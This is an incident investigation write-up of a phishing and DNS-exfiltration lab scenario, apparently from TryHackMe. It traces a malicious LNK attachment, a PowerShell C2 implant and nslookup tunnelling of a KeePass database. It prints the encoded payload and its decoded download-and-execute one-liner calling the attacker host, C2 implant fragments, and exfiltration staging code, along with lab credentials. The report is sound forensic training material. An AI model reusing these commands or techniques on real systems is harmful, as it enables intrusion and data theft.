# Incident Investigation Report
## Project Storm 1 — Phishing, Credential Theft & DNS Exfiltration

---

| Field                | Details                                                     |
|----------------------|-------------------------------------------------------------|
| **Report Title**     | Storm 1 – Targeted Phishing Campaign Against Finance Team   |
| **Incident ID**      | STORM1-2026-001                                             |
| **Report Date**      | November 2026                                               |
| **Investigator**     | Viet Tai                                                    |
| **Classification**   | Confidential – Internal Use Only                            |
| **Platform**         |  Virtual Environment                                        |
| **Target Company**   | Quick Logistics LLC                                         |
| **Victim**           | Julianne Westcott (`julianne.westcott@hotmail.com`)         |
| **Threat Group**     | Storm (targets logistics sector)                            |

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Environment & Tools](#2-environment--tools)
3. [Investigation Methodology](#3-investigation-methodology)
4. [Findings & Evidence](#4-findings--evidence)
   - 4.1 [Email Analysis](#41-email-analysis)
   - 4.2 [Endpoint Security — PowerShell Log Analysis](#42-endpoint-security--powershell-log-analysis)
   - 4.3 [Network Traffic Analysis](#43-network-traffic-analysis)
5. [Attack Timeline](#5-attack-timeline)
6. [MITRE ATT&CK Mapping](#6-mitre-attck-mapping)
7. [Indicators of Compromise (IOCs)](#7-indicators-of-compromise-iocs)
8. [Impact Assessment](#8-impact-assessment)
9. [Recommended Response](#9-recommended-response)
10. [Lessons Learned](#10-lessons-learned)

---

## 1. Executive Summary

**Quick Logistics LLC** was the target of a highly targeted spearphishing campaign orchestrated by a threat group known as **Storm**, which is known to focus on the logistics sector. The attack began when **Julianne Westcott**, a finance employee, received a fraudulent email impersonating a business partner, **B Packaging Inc.**, requesting payment for an unpaid invoice.

The phishing email was sent from `agriffin@bpakcaging[.]xyz` — a lookalike domain designed to closely mimic the legitimate `bpackaging.xyz` brand — and was delivered through the **Elastic Email** third-party mail relay service to bypass standard sender authentication checks. The email contained a password-protected ZIP archive (`Invoice.zip`) with the extraction password embedded in the email body (`Invoice_2023!`). Inside the archive was a malicious **Windows Shortcut (LNK)** file, `Invoice_20230103.lnk`, which carried a **UTF-16LE Base64-encoded PowerShell payload** in its Command Line Arguments field.

Upon the victim opening the LNK file, the encoded payload silently executed a PowerShell command that downloaded a secondary malicious script from `files[.]bpakcaging[.]xyz`. This script established a persistent **HTTP-based C2 channel** to `cdn[.]bpakcaging[.]xyz:8080`, through which the attacker issued interactive commands to the compromised workstation. The attacker then conducted internal reconnaissance using **Seatbelt** (a popular .NET-based enumeration tool), traversed the victim's file system, and identified a **KeePass password database** (`protected_data.kdbx`) as the primary exfiltration target.

Prior to exfiltrating the KeePass database, the attacker accessed the victim's **Microsoft Sticky Notes** database (`plum.sqlite`) — likely to harvest the KeePass master password stored as a note. The KeePass database was then read in its entirety, **hex-encoded byte by byte**, and exfiltrated covertly via **DNS tunnelling** using `nslookup`, sending the encoded data as subdomains to the attacker's server at `bpakcaging[.]xyz`. The exfiltrated database was successfully reconstructed and opened, revealing sensitive financial data including a **credit card number (`4024007128269551`)**.

**Conclusion:** The compromise resulted in a full credential breach. The attacker successfully exfiltrated the victim's KeePass database containing sensitive personal, financial, and system credentials. The attack demonstrated a sophisticated, multi-stage operation combining phishing, LNK-based execution, C2 over HTTP, file system reconnaissance, and DNS-based covert exfiltration.

---

## 2. Environment & Tools

### 2.1 Incident Environment

| Item              | Details                                               |
|-------------------|-------------------------------------------------------|
| **Target Company**| Quick Logistics LLC                                   |
| **Victim User**   | Julianne Westcott (`julianne.westcott@hotmail.com`)   |
| **Victim Host**   | Julianne's workstation (Windows)                      |
| **Platform**      | Virtual Machine                                       |
| **Investigation** | Offline artefact analysis — no live system access     |

### 2.2 Artefacts Provided

| Artefact           | Description                                                                 |
|--------------------|-----------------------------------------------------------------------------|
| `dump.eml`         | Raw copy of the phishing email, preserving all headers and MIME structure   |
| `powershell.json`  | JSON-formatted PowerShell Script Block logs (converted from `.evtx` via `evtx2json`) |
| `capture.pcapng`   | Full network packet capture from the victim's workstation                   |

### 2.3 Tools Used

#### Email Analysis

| Tool           | Purpose                                                                                   |
|----------------|-------------------------------------------------------------------------------------------|
| **Thunderbird** | Email client used to visually open and inspect `dump.eml` and its attachment             |
| **cat**        | Displays the raw MIME source of `dump.eml` for header and body inspection                 |
| **CyberChef**  | Decodes Base64-encoded MIME attachment data to preview the ZIP archive contents           |
| **lnkparse3**  | Python-based forensic tool for parsing `.lnk` (Windows Shortcut) binary files and extracting embedded metadata and Command Line Arguments |

#### Endpoint Security

| Tool       | Purpose                                                                                            |
|------------|----------------------------------------------------------------------------------------------------|
| **nano**   | CLI text editor used to preview the structure and format of `powershell.json` before parsing       |
| **jq**     | Command-line JSON processor; filters `ScriptBlockText` and `Timestamp` fields from PowerShell logs |
| **grep**   | Pattern matching and keyword search within jq output                                               |
| **sed**    | Stream editor for text transformation and field extraction from pipe-delimited output              |
| **base64** | Decodes Base64-encoded command strings surfaced from PowerShell Script Block logs                  |

#### Network Traffic Analysis

| Tool          | Purpose                                                                                      |
|---------------|----------------------------------------------------------------------------------------------|
| **TShark**    | CLI-based Wireshark; used for scripted filtering, DNS query extraction, and exfiltration reconstruction |
| **Wireshark** | GUI-based packet analysis; used for TCP stream reconstruction and POST payload inspection     |
| **Python**    | Custom script to convert hex-encoded DNS exfiltration output back into a binary `.kdbx` file |
| **KeePass**   | Opened the reconstructed `.kdbx` database using the harvested master password               |
| **CyberChef** | Decodes Base64/UTF-8-encoded C2 POST body payloads to recover plaintext attacker commands    |

---

## 3. Investigation Methodology

This investigation followed a structured, hypothesis-driven approach across three analysis domains, correlating findings across all three artefacts to reconstruct the complete attack chain:

### Phase 1 — Email Analysis
The investigation began with the initial attack vector. The phishing email (`dump.eml`) was opened in **Thunderbird** to examine its visual presentation to the victim, followed by raw header inspection using **cat** to identify spoofing indicators, DKIM signature infrastructure, and the encoded attachment. The ZIP attachment's Base64-encoded MIME body was decoded via **CyberChef**, and the extracted LNK file was parsed using **lnkparse** to recover the hidden PowerShell payload.

### Phase 2 — Endpoint Security (PowerShell Log Analysis)
With the payload decoded, the **PowerShell Script Block logs** (`powershell.json`) were parsed using **jq** to extract the `Timestamp` and `ScriptBlockText` fields in chronological order. This allowed full reconstruction of the attacker's command sequence: from initial C2 registration and tool download, through directory traversal and file access, to data staging and exfiltration preparation. The `cd` navigation trail required meticulous step-by-step timestamp tracking to determine the exact directory and target file accessed by the attacker.

### Phase 3 — Network Traffic Analysis
The packet capture (`capture.pcapng`) was analysed using **TShark** and **Wireshark** to corroborate and extend the PowerShell log findings. HTTP traffic from the attacker's C2 server confirmed the Python-based hosting infrastructure. TCP stream reconstruction revealed the C2 command-and-control mechanism. DNS traffic analysis identified the covert hex-encoded exfiltration tunnel. The hex data was reassembled using a **Python script** and the resulting `.kdbx` file was opened in **KeePass** using the master password recovered from the POST traffic analysis.

---

## 4. Findings & Evidence

### 4.1 Email Analysis

#### Q1 — Phishing Email Sender

**Method:** The phishing email (`dump.eml`) was opened in **Thunderbird** to view its presentation from the victim's perspective, confirming the sender's display name and email address. The raw email source was then read using `cat dump.eml` to verify the headers.

**Finding:** The email appeared to originate from **B Packaging Inc.** — a legitimate business partner of Quick Logistics LLC — creating a credible pretext for the finance employee to open the attachment without immediate suspicion. The actual sending address, however, used a **lookalike domain** (`bpakcaging[.]xyz` instead of `bpackaging.xyz`) to evade cursory visual inspection.

| Item            | Value                            |
|-----------------|----------------------------------|
| Phishing Sender | `agriffin@bpakcaging[.]xyz`      |
| Victim          | `julianne.westcott@hotmail.com`  |
| Lure            | Unpaid invoice from B Packaging Inc. |

> **Answer Q1:** `agriffin@bpakcaging[.]xyz`

> 📁 **Evidence:** `Evidence/01_email_analysis/` — `Q1_Sender_phishing_email.png`, `Q1_Plaintext_email.png`

---

#### Q2 — Third-Party Mail Relay Service

**Method:** The raw `dump.eml` source was read using `cat` and the **DKIM-Signature** and **List-Unsubscribe** headers were examined. These headers contain metadata about the mail relay infrastructure used to send the email.

**Finding:** The **DKIM-Signature** header identified **Elastic Email** as the third-party mail relay service used by the attacker. Elastic Email is a legitimate bulk email marketing platform that the attacker abused to deliver the phishing campaign. Using an established relay service lends legitimacy to the email's SPF and DKIM authentication results, reducing the likelihood of spam filter detection.

| Item              | Value           |
|-------------------|-----------------|
| Mail Relay (DKIM) | **Elastic Email** |

> **Answer Q2:** `elasticemail`

> 📁 **Evidence:** `Evidence/01_email_analysis/` — `Q2_Dkim_signature_third_party.png`

---

#### Q3 — File Inside the Encrypted Attachment

**Method:** The last section of the `dump.eml` file (the MIME attachment body) contained a large Base64-encoded block representing the `Invoice.zip` archive. This was decoded using **CyberChef** to preview the archive's internal structure without extracting it. The email body also contained the archive password (`Invoice_2023!`) written in plain text — a common tactic to bypass email gateway sandbox detonation, as automated scanners typically cannot extract password-protected archives without the key.

The ZIP was then extracted manually using the provided password, revealing the malicious file inside.

**Finding:**

| Item              | Value                   |
|-------------------|-------------------------|
| Attachment        | `Invoice.zip`           |
| Archive Password  | `Invoice_2023!`         |
| File Inside       | `Invoice_20230103.lnk`  |

The `.lnk` extension (Windows Shortcut) is a known technique for delivering malicious payloads. When executed by double-clicking, Windows follows the shortcut's embedded command rather than opening a document, silently executing the attacker's payload.

> **Answer Q3:** `Invoice_20230103.lnk`

> 📁 **Evidence:** `Evidence/01_email_analysis/` — `Q3_File_Invoice_zip.png`, `Q3_Decode_base64_string.png`, `Q1_Extract_zip_file.png`, `Q1_After_extracted.png`

---

#### Q4 — Encoded Payload in the LNK Command Line Arguments

**Method:** The extracted LNK file was parsed using **lnkparse**:

```bash
lnkparse Invoice_20230103.lnk
```

The tool outputs a structured breakdown of the LNK file's binary metadata, including the **Command Line Arguments** field — a critical artefact in LNK-based attacks, as it contains the command the shortcut will execute when triggered.

**Finding:** The Command Line Arguments field contained a long, visually obfuscated **UTF-16LE Base64-encoded** PowerShell payload. The characteristic `=` padding at the end of the string is a reliable indicator of Base64 encoding.

```
aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0
ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwA
ZQBzAC4AYgBwAGEAawBjAGEAZwBpAG4AZwAuAHgAeQB6AC8AdQBwAGQAYQB0AGUAJwApAA==
```

Decoded (UTF-16LE), this resolves to:

```powershell
iex (new-object net.webclient).downloadstring('http://files[.]bpakcaging[.]xyz/update')
```

**Analysis:** This one-liner uses `Invoke-Expression` (`iex`) to silently download and immediately execute a remote PowerShell script from the attacker's file hosting server. No file is written to disk at this stage — the script is executed entirely in memory, evading file-based antivirus detection.

> **Answer Q4:** `aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQAIABuAGUAdAAuAHcAZQBiAGMAbABpAGUAbgB0ACkALgBkAG8AdwBuAGwAbwBhAGQAcwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AYgBwAGEAawBjAGEAZwBpAG4AZwAuAHgAeQB6AC8AdQBwAGQAYQB0AGUAJwApAA==`

> 📁 **Evidence:** `Evidence/01_email_analysis/` — `Q4_Command_argument_field.png`

---

### 4.2 Endpoint Security — PowerShell Log Analysis

The PowerShell Script Block log (`powershell.json`) captures every PowerShell script block that was executed on the victim's workstation. These logs are invaluable for incident response as they record commands even when obfuscation or in-memory execution techniques are used.

**Initial Log Exploration:**

The file structure was first previewed using **nano** to understand its JSON schema. The file uses JSON formatting with key fields including `Timestamp` and `ScriptBlockText`. The **jq** tool was used to parse and filter the logs:

```bash
cat powershell.json | jq .
```

This command reads `powershell.json` and passes it to `jq`, which applies default pretty-printing for structured readability. To focus on the most relevant fields:

```bash
cat powershell.json | jq '{Timestamp, ScriptBlockText}'
```

This filters each JSON object to display only the timestamp and script block content — the two fields most useful for reconstructing the attacker's actions chronologically.

> 📁 **Evidence:** `Evidence/02_endpoint_security/` — `Q5_powershell_log_nano.png`, `Q5_jq_parse_log.png`

---

#### Q5 — C2 and File Hosting Domains

**Method:** Reviewing the `ScriptBlockText` entries chronologically, two distinct attacker-controlled domains appeared in the PowerShell commands — one for initial payload hosting and one for the interactive C2 channel.

**Finding:**

| Domain Role    | Value                         | 
|----------------|-------------------------------|
| File Hosting   | `files[.]bpakcaging[.]xyz`    |
| C2 Server      | `cdn[.]bpakcaging[.]xyz:8080` |

The first domain (`files[.]bpakcaging[.]xyz`) hosted the initial PowerShell script downloaded by the LNK payload. The second (`cdn[.]bpakcaging[.]xyz:8080`) served as the persistent C2 server through which the attacker issued interactive commands to the compromised workstation.

> **Answer Q5:** `cdn[.]bpakcaging[.]xyz` and `files[.]bpakcaging[.]xyz`

> 📁 **Evidence:** `Evidence/02_endpoint_security/` — `Q5_first_C2_domain.png`, `Q5_Second_c2_domain.png`

---

#### C2 Mechanism — How the Attacker's Shell Worked

Analysis of the PowerShell Script Block logs revealed the full C2 implant script. The following breakdown documents its operation:

```powershell
$s = 'cdn.bpakcaging.xyz:8080'
$p = 'http://'
$i = '8cce49b0-b86459bb-27fe2489'
```

- Sets the C2 server address (`cdn.bpakcaging.xyz:8080`), protocol (`http://`), and a **unique session token** (`8cce49b0-b86459bb-27fe2489`), which is split into three URI path segments and also passed in a custom HTTP header (`X-38d2-8f49`) to identify this compromised host.

```powershell
$v = Invoke-WebRequest -UseBasicParsing -Uri $p+$s+'/8cce49b0' -Headers @{"X-38d2-8f49"=$i}
```

- Registers the compromised host with the C2 server, signalling that the reverse shell is active.

**Polling loop (simplified):**
- Every 0.8 seconds, the implant sends a **GET request** to `cdn.bpakcaging.xyz:8080` to check if the attacker has queued a command.
- When a command is received, it is executed on the host.
- The **output and errors** are converted to space-separated UTF-8 byte values, then sent back to the attacker via an **HTTP POST request** to the `/27fe2489` URI endpoint.

This architecture means:
- **GET** = attacker pulling command down to the victim
- **POST** = victim sending command output back to the attacker

The C2 server was confirmed to be **Python-based** (see Q12 in Section 4.3).

---

#### Q6 — Enumeration Tool Downloaded

**Method:** Continuing the chronological analysis of `ScriptBlockText` entries, a PowerShell command was identified that downloaded a tool from the C2 infrastructure. The tool name and its purpose were confirmed through external research.

**Finding:** The attacker downloaded **Seatbelt** — a well-known .NET-based enumeration and host survey tool commonly used in post-exploitation. Seatbelt collects a wide range of system information including OS version, local users, network configuration, installed software, security settings, and stored credentials.

| Item             | Value        |
|------------------|--------------|
| Enumeration Tool | **Seatbelt** |

> **Answer Q6:** `Seatbelt`

> 📁 **Evidence:** `Evidence/02_endpoint_security/` — `Q6_Enumeration_tool_download.png`, `Q6_External_searched_tool.png`

---

#### Q7 — File Accessed Using `sq3.exe`

**Method:** This required the most time-intensive analysis of the investigation — meticulously tracing every `cd` (change directory) command issued by the attacker through the C2 shell, in chronological order based on `Timestamp`, to reconstruct the exact directory traversal path that led to the target file.

**Directory Traversal Reconstruction:**

| Timestamp | Command             | Current Path                                            |
|-----------|---------------------|---------------------------------------------------------|
| 17:10:31  | `cd C:\`            | `C:\`                                                   |
| 17:10:41  | `cd Users`          | `C:\Users\`                                             |
| 17:10:47  | `cd j.westcott`     | `C:\Users\j.westcott\`                                  |
| 17:13:53  | `cd Music`          | `C:\Users\j.westcott\Music\`                            |
| 17:19:06  | `ls` (Documents)    | Listed `protected_data.kdbx` in Documents folder        |
| 17:21:51  | `cd AppData` (from j.westcott) | `C:\Users\j.westcott\AppData\`               |
| 17:22:45  | `cd ..` (back to j.westcott)  | `C:\Users\j.westcott\`                        |
| 17:23:38  | Downloaded `sq3.exe`| Binary dropped in `C:\Users\j.westcott\`                |
| 17:25:38  | Executed `sq3.exe`  | Targeted `plum.sqlite` file in Sticky Notes path        |

The attacker downloaded `sq3.exe` — a command-line SQLite database reader — to access the **Microsoft Sticky Notes** local database file (`plum.sqlite`), which stores the user's notes in plaintext within a SQLite database. The motivation for accessing this file was to harvest any sensitive information — particularly passwords — that the victim may have stored as a sticky note.

**Full target path:**

```
C:\Users\j.westcott\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite
```

> **Answer Q7:** `C:\Users\j.westcott\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`

> 📁 **Evidence:** `Evidence/02_endpoint_security/` — `Q7_17_10_31_cd_C.png` through `Q7_17_25_38_executed_sq3.png`, `Q7_Attacker_move_folder.png`

---

#### Q8 — Software Using the File in Q7

**Finding:** The file `plum.sqlite` is the local database file used by **Microsoft Sticky Notes** — a built-in Windows application that allows users to create digital sticky notes. The application stores all note content, including any typed text, in this SQLite database in the user's AppData profile.

The attacker targeted this file because users frequently store sensitive information — including passwords and account credentials — in Sticky Notes for convenience, making it a valuable intelligence source.

> **Answer Q8:** `Microsoft Sticky Notes`

---

#### Q9 — Exfiltrated File

**Method:** Continuing the analysis of PowerShell script blocks, a command was identified that staged and encoded a specific file for exfiltration.

**Finding:** The following script was executed by the attacker:

```powershell
$file = 'protected_data.kdbx'
$destination = "167.71.211.113"
$byte = [System.IO.File]::ReadAllBytes($file)
```

**Command breakdown:**
- `$file = 'protected_data.kdbx'` — Targets the **KeePass** encrypted password database file. The `.kdbx` extension is the standard format used by KeePass Password Safe for storing encrypted credentials.
- `$destination = "167.71.211.113"` — Specifies the attacker's C2/exfiltration server IP address.
- `[System.IO.File]::ReadAllBytes($file)` — Reads the entire binary content of the `.kdbx` file into memory using a .NET method, preparing it for encoding and transmission.

The attacker's primary exfiltration objective was the victim's **KeePass password database** — a file that potentially contained all stored passwords, credentials, PINs, API keys, and sensitive notes for the victim's personal and professional accounts.

> **Answer Q9:** `protected_data.kdbx`

> 📁 **Evidence:** `Evidence/02_endpoint_security/` — `Q9_Exfiltrated_file.png`

---

#### Q10 — Encoding Used During Exfiltration

**Method:** The subsequent PowerShell command block was analysed to identify how the binary content of the `.kdbx` file was encoded for covert transmission.

**Finding:**

```powershell
$hex = $bytes | ForEach-Object ToString X2 -join ' '
```

**Command breakdown:**
- `$bytes | ForEach-Object ToString X2` — Streams every raw byte from the binary file content and converts each byte into a 2-character uppercase **hexadecimal** string (e.g., `03`, `D9`, `A2`...).
- `-join ' '` — Concatenates all individual 2-character hex values into one continuous string (e.g., `03D9A29A67FB4BB5...`).

The resulting hex string is the standard binary representation of a `.kdbx` file (starting with the KeePass magic bytes `03D9A29A`). By encoding the binary data as hexadecimal text, the attacker transformed a binary file into a form suitable for embedding within DNS query subdomains.

> **Answer Q10:** `Hexadecimal (Hex)`

> 📁 **Evidence:** `Evidence/02_endpoint_security/` — `Q10_Hex_encoded_to_exfiltrate.png`

---

#### Q11 — Tool Used for Exfiltration

**Method:** The final series of exfiltration-related PowerShell commands was analysed to identify the tool used to send the hex-encoded data out of the network.

**Finding:** The attacker used **nslookup** — a built-in Windows DNS lookup utility — to exfiltrate the hex-encoded `.kdbx` data via **DNS tunnelling**. Each chunk of the hex-encoded data was prepended to the attacker's domain as a subdomain query:

```
<hex_chunk>.bpakcaging.xyz
```

By generating DNS queries with the exfiltrated data embedded in the queried hostname, the attacker transmitted the sensitive file contents in a manner that blends with normal DNS traffic — often unmonitored or uninspected by perimeter security controls.

| Item               | Value                               |
|--------------------|-------------------------------------|
| Exfiltration Tool  | `nslookup` (built-in Windows binary)|
| Mechanism          | DNS tunnelling                      |
| Transport          | UDP port 53 (DNS queries)           |

> **Answer Q11:** `nslookup`

> 📁 **Evidence:** `Evidence/02_endpoint_security/` — `Q11_full_command_exfiltrate_and_tool_used.png`, `Q11_Important_malicious_command.png`

---

### 4.3 Network Traffic Analysis

With the full picture from the PowerShell logs established, the network packet capture (`capture.pcapng`) was analysed to corroborate findings and recover the exfiltrated file contents.

**Known malicious IP addresses at this stage:**
- `167.71.211.113` — C2 / payload server
- `159.89.205.40` — Secondary malicious IP

---

#### Q12 — Software Used to Host the C2 / Payload Server

**Method:** TShark was used to filter HTTP traffic originating from the attacker's server and display the full packet details:

```bash
tshark -r capture.pcapng -Y 'http and ip.src == 167.71.211.113' -V
```

The `-V` flag enables verbose output, which includes all protocol fields including the HTTP **Server** response header.

**Finding:** The HTTP **Server** header in the response packets identified the web server software:

| Item           | Value      |
|----------------|------------|
| C2 Server Type | **Python** (Python's built-in `http.server` module) |

> **Answer Q12:** `Python`

> 📁 **Evidence:** `Evidence/03_network_traffic/` — `Q12_software_host_payload.png`

---

#### Q13 — HTTP Method Used by C2 for Command Output

**Method:** The C2 script recovered from the PowerShell logs (see Section 4.2) was analysed alongside the packet capture to confirm the HTTP method used to return command output from the compromised host to the attacker.

```powershell
Invoke-WebRequest -Uri $p+$s+'/27fe2489' -Method POST -Body (...)
```

Additionally, Wireshark was used to filter `http.request.method == POST` and confirm POST requests to the malicious IP, then TCP stream reconstruction was performed on the identified streams.

**Finding:** The C2 implant used **HTTP POST** requests to send command output from the compromised workstation back to the attacker's C2 server. This is a common C2 design pattern — GET for pulling commands, POST for returning output — as POST requests can carry large payloads in the request body, unlike GET requests where data is limited to URL length.

> **Answer Q13:** `POST`

> 📁 **Evidence:** `Evidence/03_network_traffic/` — `Q13_Filter_post_method.png`, `Q13_Follow_malicious_ip.png`

---

#### Q13 (Master Password) — KeePass Master Password

**Method:** Wireshark was used to follow TCP streams between the victim's workstation and the attacker's C2 server, focusing on HTTP POST traffic to `167.71.211.113`. The POST request bodies contained Base64-encoded command output (the reverse of how commands arrive via GET). The streams were decoded chronologically using **CyberChef** to reconstruct the attacker's interactive session output.

Additionally, the attacker's access to `plum.sqlite` (via `sq3.exe`) was corroborated by filtering for frame content:

```bash
tshark -r capture.pcapng -Y 'frame contains "plum.sqlite"' -T fields -e frame.number -e tcp.stream
```

The resulting TCP stream number was then followed using the `-z` flag. But don't get the useful information. So, using the Wireshark and filter followd by `http.request.method == POST and ip.addr == 159.89.205.40`. Afterthat, using CyberChef to decode the encoded POST requests

**Finding:** Decoding the Base64-encoded C2 POST payloads in chronological order revealed the master password for the victim's KeePass database:

| Item                   | Value                 |
|------------------------|-----------------------|
| KeePass Master Password| `%p9^3!lL^Mz47E2GaT^y` |

> 📁 **Evidence:** `Evidence/03_network_traffic/` — `Q13_Follow_tcp_stream_plum_sqlite.png`, `Q13_Tcp_stream_plum_sqlite.png`, `Q13_Wireshark_sq3_exe.png`, `Q13_Cyberchef_decode_master_key.png`

---

#### Q14 — Credit Card Number in Exfiltrated File

**Method:** To reconstruct the exfiltrated `.kdbx` file, all DNS queries containing the hex-encoded data were extracted from the packet capture using TShark:

```bash
tshark -r capture.pcapng \
  -Y "dns.qry.name matches ".bpakcaging.xyz$" && ip.dst == 167.71.211.113" \
  -T fields -e dns.qry.name \
  | grep -v eu-west \
  | sed 's/.bpakcaging.xyz//g' \
  > protected.bin
```

**Command breakdown:**
- `-Y "dns.qry.name matches ..."` — Filters packets to DNS queries whose queried hostname ends with `.bpakcaging.xyz` and are directed to the attacker's server IP.
- `-T fields -e dns.qry.name` — Outputs only the queried domain name field, stripping all other packet information.
- `grep -v eu-west` — Excludes DNS queries related to device geolocation metadata that are not part of the exfiltrated data.
- `sed 's/.bpakcaging.xyz//g'` — Strips the `.bpakcaging.xyz` suffix from each line, leaving only the hex-encoded data chunks.
- `> protected.bin` — Writes the reassembled hex output to a file.

A **Python script** was then used to convert the hex-encoded text file back into binary format, recreating the original `.kdbx` file:

```python
import binascii

with open('protected.bin', 'r') as input_file:
    with open('protected.kdbx', 'wb') as output_file:
        for line in input_file:
            line = line.strip()                      # Remove whitespace/newlines
            binary_data = binascii.unhexlify(line)   # Convert hex text → raw bytes
            output_file.write(binary_data)            # Write bytes to .kdbx file
```

The reconstructed `protected.kdbx` was then opened in **KeePass** using the master password `%p9^3!lL^Mz47E2GaT^y`, successfully unlocking the database and revealing its contents.

**Finding:** The KeePass database contained sensitive financial information including:

| Item                | Value                  |
|---------------------|------------------------|
| Exfiltrated File    | `protected_data.kdbx`  |
| Credit Card Number  | **`4024007128269551`** |

> **Answer Q14:** `4024007128269551`

> 📁 **Evidence:** `Evidence/03_network_traffic/` — `Q14_Python_script.png`, `Q14_Keepass_open_kdbx_file.png`, `Q14_Account_number.png`

---

## 5. Attack Timeline

```
[Pre-Attack]   Attacker registers lookalike domain bpakcaging[.]xyz
               └─ Establishes file hosting at files[.]bpakcaging[.]xyz
               └─ Sets up Python HTTP C2 server at cdn[.]bpakcaging[.]xyz:8080

[Email Delivery]  Phishing email sent to julianne.westcott@hotmail.com
                  └─ Sender: agriffin@bpakcaging[.]xyz
                  └─ Relay: Elastic Email (DKIM-signed, trusted relay)
                  └─ Attachment: Invoice.zip (password: Invoice_2023!)
                  └─ Lure: Unpaid invoice from "B Packaging Inc."

[Victim Action]   Julianne opens the email and extracts Invoice.zip
                  └─ File inside: Invoice_20230103.lnk
                  └─ Victim double-clicks the LNK file

[Initial Execution]   LNK file triggers PowerShell with encoded payload
                      └─ Encoded: UTF-16LE Base64 in Command Line Arguments
                      └─ Decoded: iex (new-object net.webclient).downloadstring('http://files.bpakcaging.xyz/update')
                      └─ Execution is fileless — script runs entirely in memory

[C2 Established]  Downloaded 'update' script registers host with C2 server
                  └─ C2: cdn[.]bpakcaging[.]xyz:8080 (Python HTTP server)
                  └─ Session token: 8cce49b0-b86459bb-27fe2489
                  └─ GET every 0.8 seconds to poll for attacker commands
                  └─ POST to send command output back to C2

[Reconnaissance]  Attacker downloads Seatbelt (enumeration tool) via C2
                  └─ Collects system info, users, security config

[Discovery]       Attacker issues interactive cd/ls commands through C2 shell
                  └─ 17:10:31  cd C:\
                  └─ 17:10:41  cd Users
                  └─ 17:10:47  cd j.westcott
                  └─ 17:13:53  cd Music
                  └─ 17:19:06  ls → identifies protected_data.kdbx in Documents
                  └─ 17:21:51  cd AppData (into j.westcott profile)
                  └─ 17:22:45  cd .. (back to j.westcott)

[Credential Harvesting]  17:23:38  Downloads sq3.exe (SQLite reader)
                         └─ 17:25:38  Executes sq3.exe against plum.sqlite
                         └─ Target: Microsoft Sticky Notes database
                         └─ Objective: Extract KeePass master password stored as a note
                         └─ Master password obtained: %p9^3!lL^Mz47E2GaT^y

[Data Staging]    Attacker reads protected_data.kdbx into memory
                  └─ [System.IO.File]::ReadAllBytes('protected_data.kdbx')
                  └─ Hex-encodes entire binary content byte-by-byte
                  └─ Prepares hex chunks for DNS exfiltration

[Exfiltration]    Attacker uses nslookup to exfiltrate via DNS tunnelling
                  └─ Each hex chunk sent as a DNS query subdomain
                  └─ Format: <hex_data>.bpakcaging.xyz → 167.71.211.113
                  └─ Full .kdbx binary transmitted covertly over DNS (port 53)

[Post-Exfiltration]  Attacker reconstructs .kdbx file from DNS query log
                     └─ Opens KeePass database with harvested master password
                     └─ Accesses all stored credentials including credit card: 4024007128269551
```

---

## 6. MITRE ATT&CK Mapping

| Tactic              | Technique ID | Technique Name                                              | Evidence / Tool                                      |
|---------------------|--------------|-------------------------------------------------------------|------------------------------------------------------|
| Initial Access      | T1566.001    | Phishing: Spearphishing Attachment                          | `Invoice.zip` from `agriffin@bpakcaging[.]xyz`       |
| Execution           | T1204.002    | User Execution: Malicious File                              | Victim opened `Invoice_20230103.lnk`                 |
| Execution           | T1059.001    | Command and Scripting Interpreter: PowerShell               | UTF-16LE Base64 payload in LNK Command Line Args     |
| Defense Evasion     | T1027        | Obfuscated Files or Information                             | UTF-16LE Base64 encoding of PowerShell payload        |
| Defense Evasion     | T1140        | Deobfuscate/Decode Files or Information                     | CyberChef / built-in `base64` decode                 |
| Defense Evasion     | T1553.005    | Mark-of-the-Web Bypass (password-protected archive)         | `Invoice.zip` with password evades sandbox detonation|
| Defense Evasion     | T1218        | System Binary Proxy Execution (nslookup)                   | `nslookup` used as LOLBIN for exfiltration           |
| Discovery           | T1087.001    | Account Discovery: Local Account                            | Seatbelt enumeration                                 |
| Discovery           | T1083        | File and Directory Discovery                                | `cd`, `ls` traversal via C2 shell                    |
| Discovery           | T1057        | Process Discovery                                           | Seatbelt enumeration                                 |
| Collection          | T1005        | Data from Local System                                      | `plum.sqlite`, `protected_data.kdbx`                 |
| Collection          | T1555        | Credentials from Password Stores                            | KeePass `.kdbx` database access                      |
| Collection          | T1114        | Email Collection (Credential Reuse Risk)                    | Stored credentials in KeePass may include email      |
| Command & Control   | T1071.001    | Application Layer Protocol: Web Protocols (HTTP)            | C2 over HTTP port 8080, GET/POST                     |
| Command & Control   | T1132.001    | Data Encoding: Standard Encoding                            | UTF-8 byte-value encoding of C2 POST payloads        |
| Command & Control   | T1573        | Encrypted Channel (custom session token header)             | Custom `X-38d2-8f49` header with session token       |
| Exfiltration        | T1048.001    | Exfiltration Over Alternative Protocol: DNS                 | DNS tunnelling using `nslookup`                      |
| Exfiltration        | T1132.001    | Data Encoding: Standard Encoding                            | Hexadecimal encoding of `.kdbx` binary content       |

---

## 7. Indicators of Compromise (IOCs)

> **Note:** All domains are defanged with `[.]` notation. These IOCs are sourced from a TryHackMe virtual environment and are for educational purposes only.

### Malicious Domains & IP Addresses

| Indicator Type | Value                        | Role                                                 |
|----------------|------------------------------|------------------------------------------------------|
| Domain         | `bpakcaging[.]xyz`           | Root attacker-controlled lookalike domain            |
| Domain         | `files[.]bpakcaging[.]xyz`   | File/payload hosting server                          |
| Domain         | `cdn[.]bpakcaging[.]xyz`     | C2 server (port 8080)                                |
| IP Address     | `167.71.211.113`             | C2 server and DNS exfiltration destination           |
| IP Address     | `159.89.205.40`              | Secondary malicious infrastructure                   |
| Email Address  | `agriffin@bpakcaging[.]xyz`  | Phishing sender address (lookalike domain)           |

### Malicious Files

| File Name               | Type                  | Role                                                    |
|-------------------------|-----------------------|---------------------------------------------------------|
| `Invoice.zip`           | ZIP archive           | Phishing attachment (password: `Invoice_2023!`)         |
